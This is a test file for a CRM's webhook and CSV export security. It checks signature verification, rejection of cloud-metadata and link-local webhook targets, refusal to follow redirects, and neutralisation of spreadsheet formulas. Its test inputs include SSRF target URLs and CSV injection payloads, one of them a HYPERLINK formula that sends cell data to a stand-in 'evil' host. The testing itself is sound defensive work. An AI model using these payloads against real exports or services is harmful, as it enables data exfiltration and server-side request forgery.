// @vitest-environment node
// Security review A8 (signed webhooks), B5 (CSV formulas), B7 (webhook targets and redirects).
import { describe, it, expect, vi, afterEach } from 'vitest';
import { createHmac } from 'node:crypto';
import { signatureHeader, isValidWebhookUrl, deliver } from './webhooks';
import { csvField, toCsv, parseCsv, neutralizeFormula } from './csv';

afterEach(() => { vi.unstubAllGlobals(); });

describe('security: webhook signature', () => {
  it('is HMAC-SHA256 over "<t>.<body>" that a receiver can verify', async () => {
    const body = JSON.stringify({ id: 'evt_1', event: 'contact.created', data: { name: 'Ann' } });
    const header = await signatureHeader('s3cret', body, 1_764_770_000_123);
    const m = /^t=(\d+),v1=([0-9a-f]{64})$/.exec(header!)!;
    expect(m[1]).toBe('1764770000');
    expect(m[2]).toBe(createHmac('sha256', 's3cret').update(`${m[1]}.${body}`).digest('hex'));
    // A changed body or another secret doesn't verify.
    expect(m[2]).not.toBe(createHmac('sha256', 's3cret').update(`${m[1]}.${body} `).digest('hex'));
    expect(m[2]).not.toBe(createHmac('sha256', 'other').update(`${m[1]}.${body}`).digest('hex'));
  });

  it('deliver signs exactly the body it sends, and only when a token is set', async () => {
    const calls: { headers: Record<string, string>; body: string; redirect?: string }[] = [];
    vi.stubGlobal('fetch', vi.fn(async (_url: string, init: RequestInit) => {
      calls.push({ headers: init.headers as Record<string, string>, body: String(init.body), redirect: init.redirect });
      return new Response('', { status: 200 });
    }));
    const payload = { id: 'evt_2', event: 'contact.created', data: {} } as any;
    await deliver({ id: 'h', url: 'https://x.example', events: [], enabled: true, createdAt: 1, secret: 'tok' }, payload);
    await deliver({ id: 'h2', url: 'https://x.example', events: [], enabled: true, createdAt: 1 }, payload);
    const [signed, plain] = calls;
    const m = /^t=(\d+),v1=([0-9a-f]{64})$/.exec(signed.headers['X-CRM-Signature'])!;
    expect(m[2]).toBe(createHmac('sha256', 'tok').update(`${m[1]}.${signed.body}`).digest('hex'));
    expect(plain.headers['X-CRM-Signature']).toBeUndefined();
    expect(signed.redirect).toBe('manual');
  });
});

describe('security: webhook targets and redirects', () => {
  it('refuses link-local, metadata and unspecified hosts; keeps LAN and normal hosts', () => {
    for (const bad of ['https://169.254.169.254/latest', 'https://metadata.google.internal/', 'https://0.0.0.0/', 'https://[fe80::1]/', 'http://example.com', 'https://u:p@example.com']) {
      expect(isValidWebhookUrl(bad), bad).not.toBeNull();
    }
    for (const ok of ['https://hooks.zapier.com/x', 'https://192.168.1.20/n8n', 'http://localhost:8787/hook']) {
      expect(isValidWebhookUrl(ok), ok).toBeNull();
    }
  });

  it('a redirect counts as delivered but is not followed', async () => {
    const fetchSpy = vi.fn(async () => {
      const r = new Response(null, { status: 200 });
      Object.defineProperty(r, 'type', { value: 'opaqueredirect' });
      Object.defineProperty(r, 'status', { value: 0 });
      Object.defineProperty(r, 'ok', { value: false });
      return r;
    });
    vi.stubGlobal('fetch', fetchSpy);
    const d = await deliver({ id: 'h', url: 'https://script.google.com/macros/s/x/exec', events: [], enabled: true, createdAt: 1 }, { id: 'e', event: 'contact.created', data: {} } as any);
    expect(d.ok).toBe(true);
    expect(fetchSpy).toHaveBeenCalledTimes(1);
  });
});

describe('security: CSV formula injection', () => {
  it('neutralises formula-looking cells but not plain numbers', () => {
    for (const f of ['=1+1', '+cmd|x', '-2+3', '@SUM(A1)', '\t=x', '=HYPERLINK("https://evil/?"&A2,"x")']) {
      expect(neutralizeFormula(f).startsWith("'"), f).toBe(true);
    }
    for (const n of ['-5', '+1.5', '42', 'Ann', '']) expect(neutralizeFormula(n)).toBe(n);
    expect(csvField('=1+1')).toBe("'=1+1");
  });

  it('round-trips through export and import unchanged', () => {
    const rows = [['name', 'note'], ['Ann', '=HYPERLINK("x")'], ['Bob', '-5'], ['Cy', '@mention']];
    expect(parseCsv(toCsv(rows))).toEqual(rows);
  });
});
